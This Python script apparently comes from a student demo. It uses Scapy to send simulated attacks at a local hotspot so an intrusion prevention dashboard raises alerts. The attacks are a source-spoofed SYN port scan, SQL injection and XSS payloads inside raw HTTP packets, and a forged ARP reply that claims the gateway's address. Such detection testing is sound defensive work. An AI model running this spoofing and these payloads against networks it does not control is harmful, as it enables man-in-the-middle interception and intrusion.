import time
import sys
import threading

try:
    from scapy.all import IP, TCP, ARP, Raw, send, sendp, Ether, conf
    conf.verb = 0  # Hide scapy default output
except ImportError:
    print("[-] Scapy is not installed. Please run: pip install scapy")
    sys.exit(1)

def print_banner():
    print("="*60)
    print("   M.TECH DEMO: ADVANCED ATTACK SIMULATOR (NIPS TESTING)")
    print("="*60)
    print("NOTE: To test the system properly, ensure you have at least")
    print("one device (like your phone) connected to the Hotspot.")
    print("You will need its IP address from the NIPS Dashboard.")
    print("="*60)

def simulate_port_scan(gateway_ip, spoofed_ip):
    print(f"\n[*] Launching Port Scan (Nmap stealth SYN scan imitation)...")
    print(f"[*] Spoofing source IP as: {spoofed_ip}")
    print(f"[*] Target IP: {gateway_ip}")
    
    # Send 25 SYN packets to different ports very fast (< 3 seconds)
    for port in range(100, 126):
        # Create a TCP SYN packet
        packet = IP(src=spoofed_ip, dst=gateway_ip) / TCP(dport=port, flags="S")
        send(packet, verbose=False)
        time.sleep(0.05) # Tiny delay
        
    print("[+] Port scan complete. Check NIPS Dashboard for 'Reconnaissance' alert!")

def simulate_sqli(gateway_ip, spoofed_ip):
    print(f"\n[*] Launching Deep Packet SQL Injection Attack...")
    print(f"[*] Spoofing source IP as: {spoofed_ip}")
    
    # Craft a fake HTTP request containing a classic SQLi payload
    payload = b"GET /login.php?username=admin' OR 1=1 -- HTTP/1.1\r\nHost: target.com\r\n\r\n"
    
    packet = IP(src=spoofed_ip, dst=gateway_ip) / TCP(dport=80, flags="PA") / Raw(load=payload)
    send(packet, verbose=False)
    
    print("[+] SQLi payload sent. Check NIPS Dashboard for 'SQL Injection (DPI)' alert!")

def simulate_xss(gateway_ip, spoofed_ip):
    print(f"\n[*] Launching Deep Packet Cross-Site Scripting (XSS) Attack...")
    print(f"[*] Spoofing source IP as: {spoofed_ip}")
    
    # Craft a fake HTTP request containing an XSS payload
    payload = b"GET /search?q=<script>alert('You are hacked')</script> HTTP/1.1\r\nHost: target.com\r\n\r\n"
    
    packet = IP(src=spoofed_ip, dst=gateway_ip) / TCP(dport=80, flags="PA") / Raw(load=payload)
    send(packet, verbose=False)
    
    print("[+] XSS payload sent. Check NIPS Dashboard for 'Cross-Site Scripting' alert!")

def simulate_arp_spoofing(gateway_ip):
    print(f"\n[*] Launching Layer-2 ARP Spoofing / MITM Attack...")
    print(f"[*] Claiming to be Gateway: {gateway_ip}")
    
    # We craft an ARP reply (op=2) saying "I am the gateway (192.168.137.1) and my MAC is 00:11:22:33:44:55"
    # We broadcast this to everyone on the network so the Deep Security Engine catches it.
    fake_mac = "00:11:22:33:44:55"
    packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=gateway_ip, hwsrc=fake_mac, pdst="192.168.137.255")
    
    sendp(packet, verbose=False)
    
    print("[+] Fake ARP broadcast sent. Check NIPS Dashboard for 'ARP Spoofing / MITM' alert!")

def main():
    print_banner()
    
    gateway_ip = "192.168.137.1"
    
    while True:
        target_ip = input(f"\nEnter the IP of an ACTIVE connected device to use as the 'Attacker' \n(Go to your dashboard to find your phone's IP, e.g., 192.168.137.X): ").strip()
        if target_ip:
            break
        print("Invalid IP. Please try again.")

    while True:
        print("\n" + "-"*40)
        print("SELECT ATTACK VECTOR TO SIMULATE:")
        print("1. TCP SYN Port Scan (Reconnaissance)")
        print("2. SQL Injection (DPI Application Layer)")
        print("3. Cross-Site Scripting [XSS] (DPI Application Layer)")
        print("4. ARP Spoofing (MITM Layer 2 Attack)")
        print("5. Exit")
        print("-" * 40)
        
        choice = input("Enter choice (1-5): ").strip()
        
        if choice == '1':
            simulate_port_scan(gateway_ip, target_ip)
        elif choice == '2':
            simulate_sqli(gateway_ip, target_ip)
        elif choice == '3':
            simulate_xss(gateway_ip, target_ip)
        elif choice == '4':
            simulate_arp_spoofing(gateway_ip)
        elif choice == '5':
            print("Exiting simulator...")
            break
        else:
            print("Invalid choice.")
            
        time.sleep(2) # Brief pause before showing menu again

if __name__ == "__main__":
    main()
